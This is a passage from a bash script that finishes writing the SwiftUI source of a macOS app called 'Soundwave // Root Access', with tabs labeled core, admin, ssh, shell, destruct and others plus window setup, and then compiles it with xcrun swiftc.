                                    .background(RoundedRectangle(cornerRadius: 8).fill(state.currentTab == tab ? (tab == .destruct ? Color.red : Color.green) : Color.black.opacity(0.5)))
                                    .overlay(RoundedRectangle(cornerRadius: 8).stroke(state.currentTab == tab ? Color.clear : (tab == .destruct ? Color.red.opacity(0.4) : Color.green.opacity(0.2)), lineWidth: 1))
                                    .contentShape(Rectangle())
                            }.buttonStyle(PlainButtonStyle())
                        }
                    }
                    .padding(.horizontal, 15).padding(.vertical, 15).background(Color.black.opacity(0.9))
                    .overlay(Rectangle().frame(height: 1).foregroundColor(Color.green.opacity(0.2)), alignment: .bottom)
                    
                    ZStack {
                        switch state.currentTab {
                        case .core: CoreTab().environmentObject(state)
                        case .admin: AdminTab().environmentObject(state)
                        case .ssh: SSHTab().environmentObject(state)
                        case .mcp: MCPTab().environmentObject(state)
                        case .iphone: iPhoneTab().environmentObject(state)
                        case .video: VideoTab().environmentObject(state)
                        case .shell: ShellTab().environmentObject(state)
                        case .destruct: DestructTab().environmentObject(state)
                        }
                    }.frame(maxWidth: .infinity, maxHeight: .infinity)
                    .transition(.asymmetric(insertion: .move(edge: .trailing).combined(with: .opacity), removal: .move(edge: .leading).combined(with: .opacity)))
                }
            }
        }.frame(minWidth: 1100, minHeight: 650)
        .sheet(isPresented: $state.showBackdropGallery) {
            BackdropGalleryView().environmentObject(state)
        }
    }
}

class AppDelegate: NSObject, NSApplicationDelegate {
    var window: NSWindow!
    func applicationDidFinishLaunching(_ notification: Notification) {
        window = NSWindow(contentRect: NSRect(x: 0, y: 0, width: 1100, height: 650), styleMask: [.titled, .closable, .miniaturizable, .fullSizeContentView], backing: .buffered, defer: false)
        window.center(); window.title = "Soundwave // Root Access"
        window.titlebarAppearsTransparent = true; window.backgroundColor = .black
        window.contentView = NSHostingView(rootView: ContentView())
        window.makeKeyAndOrderFront(nil); NSApp.activate(ignoringOtherApps: true)
    }
}

let app = NSApplication.shared
let delegate = AppDelegate()
app.delegate = delegate
app.run()
SWIFT

echo -e "${C_CYAN}[*] 4. Compiling the app...${C_RESET}"
if command -v xcrun &> /dev/null; then
    xcrun --sdk macosx swiftc "$APP_DIR/MacOS/main.swift" -o "$APP_DIR/MacOS/Soundwave" -framework SwiftUI -framework AppKit -framework AVKit -framework AVFoundation -framework UniformTypeIdentifiers
    if [ $? -eq 0 ]; then
        echo -e "${C_GREEN}✅ App built successfully!${C_RESET}"
    else
        echo -e "${C_RED}❌ Compilation failed.${C_RESET}"
    fi
else
    echo -e "${C_RED}❌ xcrun not found. Run this in normal macOS.${C_RESET}"
fi
